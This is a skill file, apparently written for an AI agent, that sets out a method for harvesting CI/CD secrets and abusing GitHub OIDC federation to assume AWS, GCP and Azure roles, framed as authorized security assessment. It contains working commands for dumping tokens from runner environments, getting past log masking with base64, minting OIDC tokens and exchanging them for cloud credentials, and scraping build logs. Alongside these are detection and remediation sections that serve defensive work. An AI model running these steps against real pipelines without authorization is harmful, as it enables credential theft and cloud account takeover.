---
name: godmode-cicd-secrets
description: "CI/CD secret and cloud-identity abuse for authorized assessments: extract secrets from pipeline environments, logs, and build artifacts (GitHub Actions ACTIONS_RUNTIME_TOKEN / ArtiPACKED artifact leaks), abuse OIDC federation to assume cloud roles (GitHub/GitLab → AWS STS, GCP Workload Identity, Azure) when trust policies miss a scoped sub condition, steal runner registration/GITHUB tokens, poison artifacts and caches to exfiltrate, exploit vault/secret-manager misconfiguration, and understand secret-dump-to-log compromises (tj-actions CVE-2025-30066) and worm-driven secret harvesting (Shai-Hulud + TruffleHog). Load when a pipeline exposes secrets, OIDC, or cloud credentials, after getting execution on a runner, or when reviewing CI secret handling and cloud trust policies."
version: "1.2.0"
last_verified: "2026-12-25"
category: cicd
surface: "CI/CD secrets, runner tokens, and cloud OIDC federation"
severity: critical
difficulty: advanced
triggers:
  - "ci/cd secrets"
  - "oidc federation abuse"
  - "github actions oidc aws"
  - "actions_runtime_token"
  - "artipacked"
  - "runner token theft"
  - "cache poisoning secrets"
  - "pipeline secret exfiltration"
  - "assume role from ci"
tags:
  - cicd
  - secrets
  - oidc
  - cloud
  - supply-chain
mitre:
  - T1552.001
  - T1552.004
  - T1550.001
  - T1078.004
cwe:
  - CWE-522
  - CWE-532
  - CWE-287
owasp:
  - "CICD-SEC-6"
  - "CICD-SEC-7"
  - "A07:2021"
capec:
  - CAPEC-37
tools:
  - trufflehog
  - gato
  - gitleaks
  - aws-cli
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cicd-pipeline
  - godmode-kubernetes
  - godmode-supply-chain
authorization: required
sources:
  - title: "Palo Alto Unit 42 — ArtiPACKED: Hacking Giants Through a Race Condition in GitHub Actions Artifacts"
    url: "https://unit42.paloaltonetworks.com/github-repo-artifacts-leak-tokens/"
    date: "2024-08"
    kind: research
  - title: "Cloud Security Alliance — OIDC Trust Chain Abuse for Cloud Takeover (UNC6426: nx → AWS Admin)"
    url: "https://labs.cloudsecurityalliance.org/research/csa-research-note-oidc-trust-chain-abuse-cloud-takeover-2026/"
    date: "2026-03"
    kind: research
  - title: "GitHub Docs — About security hardening with OpenID Connect"
    url: "https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect"
    kind: docs
  - title: "Unit 42 — OIDC Misconfigurations in CI/CD"
    url: "https://unit42.paloaltonetworks.com/oidc-misconfigurations-in-ci-cd/"
    kind: research
  - title: "OWASP Top 10 CI/CD Security Risks (CICD-SEC-6/7)"
    url: "https://owasp.org/www-project-top-10-ci-cd-security-risks/"
    kind: standard
  - title: "CodeQL — GitHub Actions cache poisoning code injection"
    url: "https://codeql.github.com/codeql-query-help/actions/actions-cache-poisoning-code-injection/"
    kind: docs
  - title: "TruffleHog — secret scanning"
    url: "https://github.com/trufflesecurity/trufflehog"
    kind: tool
  - title: "Unit 42 — GitHub Actions supply-chain attack: tj-actions dumps secrets to logs (CVE-2025-30066)"
    url: "https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/"
    date: "2025-03"
    kind: research
  - title: "Unit 42 — Shai-Hulud npm worm: secret harvesting & public-repo exfiltration"
    url: "https://unit42.paloaltonetworks.com/npm-supply-chain-attack/"
    date: "2025-11"
    kind: research
  - title: "Chainguard / Octo-STS & GitHub OIDC hardening research"
    url: "https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/using-openid-connect-with-reusable-workflows"
    kind: docs
---

# CI/CD Secrets & Cloud Identity Abuse — Methodology

Once you can run code in a pipeline (or read its artifacts/logs), the pipeline's secrets and — increasingly — its **cloud identity** are the real prize. Modern pipelines minted short-lived OIDC tokens to avoid long-lived keys, but a loose trust policy turns that convenience into a direct path to cloud admin. This skill is the "what do I steal and how do I turn it into cloud access" half of CI/CD testing; `godmode-cicd-pipeline` is how you get the execution in the first place.

> **Authorization:** Extracting secrets and assuming cloud roles reaches far beyond the repo — into the cloud account and everything it owns. Only do this in a written scope that explicitly includes the cloud environment. Prove access with a read-only identity check; never use harvested credentials to touch data or create resources without sign-off. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Inventory what the pipeline holds:** `secrets`/`env`, OIDC (`id-token: write`), runner tokens, service connections, vault integrations.
2. **Grab secrets from the easy sources first:** env on the runner, build logs, downloadable artifacts, caches, git history.
3. **If OIDC is present, enumerate the cloud trust policy** and test whether the `sub`/`aud` claims are scoped tightly enough to block your context.
4. **Exchange the OIDC token for cloud credentials**, confirm identity read-only.
5. **Prove impact safely** (callback / `sts get-caller-identity`), document the exact secret source or trust-policy gap, remediate.

---

## Reconnaissance & Surface Mapping

```bash
# From a runner you control (after PPE from godmode-cicd-pipeline):
env | sort                                  # secrets injected as env, plus CI metadata
printenv | grep -iE 'TOKEN|SECRET|KEY|PASSWORD|AWS_|AZURE_|GCP_|OIDC|ACTIONS_'
cat $GITHUB_ENV $GITHUB_OUTPUT 2>/dev/null   # inter-step passing can leak
# GitHub Actions runner holds these high-value vars:
#   GITHUB_TOKEN              - scoped repo token (perms per workflow `permissions:`)
#   ACTIONS_ID_TOKEN_REQUEST_URL / _TOKEN   - the OIDC token endpoint (cloud federation!)
#   ACTIONS_RUNTIME_TOKEN     - undocumented; artifact/cache API (ArtiPACKED)

# Static sources (repo, history, logs, artifacts)
trufflehog git file://. --results=verified          # verified live secrets in history
gitleaks detect --source . -v
gato enumerate -r <org>/<repo>                       # workflow secrets & OIDC usage
```

**Secret-source ranking (try in order):**

| Source | How to read | Notes |
|---|---|---|
| Runner `env` | `env` after code exec | fastest; `secrets.*` land here when mapped |
| Build logs | pipeline UI / log API | masking is incomplete; base64/split secrets slip through |
| Artifacts | artifact download API | ArtiPACKED: whole `.git`, env dumps, tokens uploaded by mistake |
| Cache | cache restore | may contain credentials baked into `node_modules`/toolchains |
| Git history | trufflehog/gitleaks | removed-but-committed keys live forever |
| OIDC | token endpoint → STS | not a static secret — a live path to cloud (below) |

---

## Exploitation

### Secrets from the runner environment & inter-step files

GitHub masks `secrets.*` in logs, but masking is a string match — secrets that are transformed (base64, split, JSON-wrapped) print in the clear. With code execution, just read `env`. Watch `$GITHUB_ENV`/`$GITHUB_OUTPUT`: a value written there by one step is readable by later steps and sometimes logged.

```bash
# Masking-bypass demonstration (authorized): transform defeats the log matcher
echo "${SECRET}" | base64            # not masked -> visible in logs
echo "${SECRET:0:4}...${SECRET: -4}" # partial reveal
```

### ArtiPACKED — token/secret leaks via GitHub Actions artifacts

Unit 42's ArtiPACKED (2024) showed that workflows routinely upload artifacts containing the full checkout (including `.git` with tokens), environment dumps, or the undocumented `ACTIONS_RUNTIME_TOKEN`. Because artifacts from public repos are downloadable, an attacker can grab the runtime token and — within its validity window — **overwrite the legitimate artifact with a malicious one** (a race the downstream privileged workflow then trusts).

```bash
# Download artifacts and scan them
gh api repos/<org>/<repo>/actions/artifacts --paginate | jq '.artifacts[].archive_download_url'
# unzip and scan for .git, env dumps, tokens
trufflehog filesystem ./artifact-extracted --results=verified
# ACTIONS_RUNTIME_TOKEN found -> artifact replace race (see ArtiPACKED); treat as critical
```

### OIDC federation abuse — the cloud-takeover path

This is the highest-impact modern CI finding. A workflow with `permissions: id-token: write` can request a signed OIDC JWT and exchange it for cloud credentials. Security depends entirely on the **cloud-side trust policy**: if it trusts the provider (`aud`) but **doesn't pin a specific `sub`** (repo, branch, environment, or even any specific repo at all), then *any* workflow that can mint a token for that provider — including a PPE'd fork run — can assume the role.

CSA's UNC6426 case: an npm (nx) supply-chain compromise reached a pipeline whose AWS IAM role trusted the GitHub OIDC provider as a federated principal but **lacked an adequately scoped `sub` condition**; the attacker exchanged the JWT for STS credentials for the role within minutes and reached AWS admin.

```bash
# 1. From the runner, mint an OIDC token for the target cloud audience
OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
# Inspect the claims that the cloud trust policy should be checking:
echo "$OIDC" | cut -d. -f2 | base64 -d 2>/dev/null | jq   # sub, aud, repository, ref, environment

# 2. Exchange for AWS creds (role ARN often discoverable in the workflow/IaC)
aws sts assume-role-with-web-identity \
  --role-arn arn:aws:iam::<acct>:role/<role> \
  --role-session-name godmode-poc \
  --web-identity-token "$OIDC" > creds.json

# 3. Confirm identity ONLY (read-only proof)
AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... aws sts get-caller-identity
```

- **GCP Workload Identity Federation:** exchange the OIDC token at `sts.googleapis.com:token` then impersonate a service account — check the WIF pool's attribute condition/mapping for the same `sub`/`repository` scoping gap.
- **Azure:** federated credentials on an app registration keyed by `subject` — a missing/loose subject means any matching workflow can get an AAD token.

The finding is usually *the trust policy*, not the token: report the exact missing `sub`/attribute condition.

### Runner registration token theft

The runner registration/removal token (and the long-lived PAT behind self-hosted runner setup) lets an attacker register a rogue runner to intercept jobs, or persist. Found in runner config (`.runner`, `.credentials`), setup scripts, or minted via a PAT/GitHub App token with repo `administration` (the workflow `GITHUB_TOKEN` has **no** `administration` permission and cannot manage runners). On GitLab, the runner registration token / authentication token plays the same role.

### Cache poisoning for secret exfiltration

A cache written by an untrusted branch and restored by a privileged job can smuggle an exfil step or a backdoored dependency that reads secrets at restore time (CodeQL documents this as cache-poisoning code injection). Pair with `godmode-cicd-pipeline` cache poisoning: here the goal is to get the *privileged* job to leak its secrets to your collaborator.

### Vault / secret-manager misconfiguration

CI often authenticates to HashiCorp Vault / cloud secret managers via a CI identity. Misconfigs: a Vault AppRole `secret_id` committed in the repo, a Vault policy far broader than the job needs, or a GitHub/GitLab→Vault JWT auth role with the same loose-`bound_claims` problem as OIDC above. Enumerate the Vault token's policies (`vault token capabilities <path>`) and read only what's in scope.

### Secret-dump-to-log and worm harvesting (the 2025 class)

A backdoored action can harvest the *whole* runner's secrets without you writing a payload (canonical tj-actions write-up: `godmode-cicd-pipeline`). **tj-actions/changed-files (CVE-2025-30066)** base64-encoded a dump of the runner process memory into the **public build log**, exposing every secret and the `GITHUB_TOKEN` across 23k+ repos — anyone could read the logs after the fact. **Shai-Hulud** (npm worm) ran **TruffleHog** on the runner/host to find more secrets, exfiltrated them by committing to a public GitHub repo under the victim's account, and minted new workflows to persist. For an assessment, the lessons are concrete: (1) build **logs are a secret store** — scan historical logs; (2) any third-party action is a potential secret-exfil channel — a mutable-tag reference is a standing exposure; (3) **once a secret touches a runner that ran untrusted/compromised code, treat it as burned** and recommend rotation.

```bash
# Scan historical run logs for leaked/transformed secrets (authorized)
gh run list -R <org>/<repo> --limit 50 --json databaseId -q '.[].databaseId' | while read id; do
  gh run view "$id" -R <org>/<repo> --log 2>/dev/null; done | grep -iE 'AKIA|ghp_|gho_|eyJ|-----BEGIN'
# A base64 blob in a log is the tj-actions tell — decode (authorized) to confirm it is a secret dump.
# Public-repo exfil check (Shai-Hulud): look for an attacker-created public repo holding dumped secrets.
```

---

## Command Arsenal

The blocks above cover the common path. The **full, copy-paste arsenal** — runner-env/inter-step harvesting, static scanning (trufflehog/gitleaks/gato) across history and logs, the complete ArtiPACKED artifact-pull + `ACTIONS_RUNTIME_TOKEN` flow, the full OIDC→cloud exchange for AWS/GCP/Azure with claim inspection, runner-registration-token theft, cache-poisoning-for-exfil, and Vault/secret-manager enumeration — is in [`arsenal.md`](arsenal.md). Load it for the full set for a specific secret source or cloud.

Minimum high-signal set:
```bash
printenv | grep -iE 'TOKEN|SECRET|KEY|PASSWORD|AWS_|AZURE_|GCP_|OIDC|ACTIONS_'      # runner env
trufflehog git file://. --results=verified                                          # history
OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
echo "$OIDC" | cut -d. -f2 | base64 -d 2>/dev/null | jq                             # inspect sub/aud
aws sts assume-role-with-web-identity --role-arn <arn> --role-session-name poc --web-identity-token "$OIDC"
aws sts get-caller-identity                                                         # read-only proof, stop
```

## Bypass Playbook

Stealing a secret or an identity usually means stepping around a mask, a scope, or a trust condition. Each lever below ties to the control it defeats and the observable; the **full playbook** (log-mask defeats, OIDC `sub`/WIF/subject gap taxonomy per cloud, token-audience constraints, Vault `bound_claims` gaps) is in [`bypasses.md`](bypasses.md).

- **Log masking** is a literal match. *Bypass:* transform the secret (base64/split/`sha256`/JSON) or dump process memory (tj-actions) so the literal never prints. *Observable:* entropy/base64 blobs in logs; `$GITHUB_OUTPUT` leakage.
- **OIDC over long-lived keys** is meant to shrink blast radius. *Bypass:* the token is only as safe as the **cloud trust policy** — a missing/loose `sub` (or GCP WIF attribute condition, or Azure federated `subject`) lets *any* matching (or PPE'd fork) workflow assume the role. The finding is the policy, not the token. *Observable:* `AssumeRoleWithWebIdentity` with a `sub` that doesn't match an expected repo/branch/environment.
- **Token audience binding** limits reuse. *Bypass:* request the token with the right `audience` for the target cloud — a token minted for `sts.amazonaws.com` is useless against GCP; mint per-cloud. *Observable:* OIDC token requests for unexpected audiences.
- **`GITHUB_TOKEN` least privilege** limits what execution buys you. *Bypass:* find workflows with `write-all` (broad repo writes). Runner-registration theft needs a PAT/App token with repo `administration` — the GITHUB_TOKEN has no `administration` scope. *Observable:* admin-token runner-management calls; new runner registrations.

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2026-03 | **OIDC trust-chain abuse → cloud admin (UNC6426)** via missing scoped `sub` after nx supply-chain compromise | AWS roles federating GitHub OIDC w/ loose trust | CSA research note |
| 2025-03 | **tj-actions/changed-files (CVE-2025-30066)** base64-dumped runner process memory (all secrets + `GITHUB_TOKEN`) into **public build logs** across 23k+ repos | repos using the action on a mutable tag | Logs = secret store; rotate everything the runner held; Unit 42 (CISA KEV) |
| 2025-09/11 | **Shai-Hulud worm** ran TruffleHog on runners/hosts, exfiltrated secrets by committing to a public repo under the victim's account, minted persistence workflows | CI reachable from compromised npm deps | Rotate npm/PAT/SSH/cloud keys; Unit 42 / Trend Micro |
| 2024-08 | **ArtiPACKED** — `ACTIONS_RUNTIME_TOKEN` & full checkouts leaked in public artifacts; artifact-replace race | GitHub Actions artifact uploads | Unit 42 |
| 2024 | **Cache poisoning → secret exfil / code injection** on restore in privileged jobs | shared caches across trust levels | CodeQL / Adnan Khan |
| ongoing | **Loose OIDC `sub` / WIF attribute conditions** = any matching (or PPE'd) workflow assumes the role | GitHub/GitLab → AWS/GCP/Azure | Unit 42 OIDC misconfig; GitHub docs |
| ongoing | **Incomplete log masking** — transformed secrets print in logs | all CI platforms | base64/split/JSON defeats the matcher |

Verify advisory/version details against the source before asserting applicability.

## Proving Impact (Safe PoC)

- **Identity, not action.** For cloud creds, run `aws sts get-caller-identity` / `gcloud auth list` / Azure `az account show` and stop. Do not list buckets, read data, or create resources without explicit approval.
- **Fingerprint secrets.** Prove you read a secret with a hash prefix (`sha256sum | cut -c1-8`) or last-4, not the value.
- **Callback for exfil paths.** Demonstrate exfil capability with a benign request to your collaborator carrying a marker, not the real secret.
- **Scope the trust-policy finding precisely:** the role ARN / WIF pool, the claims present in your token, and the missing `sub`/attribute condition. That single diff is the remediation.

## Detection / Defender View

- **Cloud side (highest signal):** CloudTrail `AssumeRoleWithWebIdentity` / GCP STS token exchanges / Azure federated-credential sign-ins from unexpected repos, branches, or at unusual times; alert when the `sub` of a web-identity assume doesn't match an expected repo/environment.
- **GitHub:** OIDC token requests (`id-token`) from PR-triggered runs; artifact downloads of sensitive artifacts; new self-hosted runner registrations; runner-management REST calls made with an admin PAT/App token (not the GITHUB_TOKEN, which lacks `administration`).
- **Logs:** base64/entropy strings in build logs (masking-bypass); secrets appearing in `$GITHUB_OUTPUT`.
- **Runner:** outbound to OAST/unknown hosts right after secrets are set; processes reading `.credentials`/`.runner`.
- **Hunt:** cloud roles whose trust policy federates a CI provider with no `sub` condition; Vault JWT roles with wildcard `bound_claims`; artifacts containing `.git` or `ACTIONS_RUNTIME_TOKEN`; **base64/memory-dump blobs in build logs** (tj-actions pattern) and historical logs that were public; TruffleHog execution on runners and attacker-created public repos holding dumped secrets (Shai-Hulud); any secret that touched a runner which ran a compromised/untrusted action — treat as burned and rotate.

## Remediation

- **Pin OIDC trust policies tightly.** Require a specific `sub` (`repo:org/name:ref:refs/heads/main`, or `:environment:prod`) **and** `aud`; never trust a provider with only `aud`. On GCP WIF set an attribute condition on `assertion.repository`/`sub`; on Azure pin the federated credential `subject`.
- **Gate privileged OIDC behind environments** with required reviewers; only grant `id-token: write` to the jobs that deploy.
- **Short-lived everything.** Prefer OIDC over long-lived cloud keys; where keys exist, rotate and scope them; use projected/short-lived tokens.
- **Don't put secrets where they leak.** No secrets in artifacts; exclude `.git` and env dumps from uploads; don't log transformed secrets; use OIDC not stored keys.
- **Scan continuously.** trufflehog/gitleaks in CI and on history **and on build logs**; fail builds on verified secrets; rotate anything found. After any compromised-action advisory (tj-actions-style) or worm exposure (Shai-Hulud), **rotate every secret the affected runners could have seen** — a secret that touched a runner running untrusted code is burned.
- **Harden runners & Vault.** Ephemeral/JIT runners; least-privilege Vault policies and tightly `bound_claims` JWT auth roles; never commit `secret_id`.
- **Least-privilege `GITHUB_TOKEN`** (`contents: read` default; no `administration`).

## Engagement Cheatsheet

```bash
# 1. Harvest from runner
env | grep -iE 'TOKEN|SECRET|KEY|AWS_|OIDC|ACTIONS_'; trufflehog git file://. --results=verified
# 2. Artifacts (ArtiPACKED)
gh api repos/<org>/<repo>/actions/artifacts --paginate ; # download, scan for .git / RUNTIME_TOKEN
# 3. OIDC -> cloud
OIDC=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
echo "$OIDC" | cut -d. -f2 | base64 -d | jq        # inspect sub/aud the policy should pin
aws sts assume-role-with-web-identity --role-arn <arn> --role-session-name poc --web-identity-token "$OIDC"
aws sts get-caller-identity                         # read-only proof, stop here
# 4. Document the exact secret source / missing sub condition; remediate
```

## Pitfalls & OPSEC

- An OIDC token is only useful if a cloud trust policy accepts it — a token alone isn't the finding; the **loose trust policy** is. Always inspect the claims and the policy.
- Tokens are short-lived (minutes) and audience-bound — a token minted for `sts.amazonaws.com` won't work against GCP; request the right `audience`.
- Cloud `AssumeRoleWithWebIdentity` is logged in CloudTrail with your session name and source — pick an obvious PoC session name and coordinate.
- Log masking hides exact matches only; still, don't deliberately dump real secrets into logs — use fingerprints.
- `GITHUB_TOKEN` scope is per-workflow `permissions:`; a token may be read-only even if you have execution — check before claiming write/registration abuse.
- Using harvested cloud creds beyond `get-caller-identity` can touch production and customer data — get explicit approval first.

## Key References

- CWE-522 (insufficiently protected credentials), CWE-532 (info in logs), CWE-287; OWASP A07:2021; OWASP CI/CD Top 10 CICD-SEC-6 (Insufficient Credential Hygiene), CICD-SEC-7 (Insecure System Config); CAPEC-37; ATT&CK T1552.001/.004, T1550.001, T1078.004.
- Unit 42 — ArtiPACKED — https://unit42.paloaltonetworks.com/github-repo-artifacts-leak-tokens/
- CSA — OIDC Trust Chain Abuse (UNC6426 nx→AWS) — https://labs.cloudsecurityalliance.org/research/csa-research-note-oidc-trust-chain-abuse-cloud-takeover-2026/
- GitHub Docs — Security hardening with OpenID Connect — https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect
- Unit 42 — OIDC Misconfigurations in CI/CD — https://unit42.paloaltonetworks.com/oidc-misconfigurations-in-ci-cd/
- OWASP Top 10 CI/CD Security Risks — https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Unit 42 — tj-actions secret-dump-to-log (CVE-2025-30066) — https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/ ; Shai-Hulud worm — https://unit42.paloaltonetworks.com/npm-supply-chain-attack/
- Tools: TruffleHog https://github.com/trufflesecurity/trufflehog · gitleaks https://github.com/gitleaks/gitleaks · Gato https://github.com/praetorian-inc/gato
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full harvest + OIDC-exchange set) · [`bypasses.md`](bypasses.md) (mask/OIDC-trust/audience/token-scope evasion).
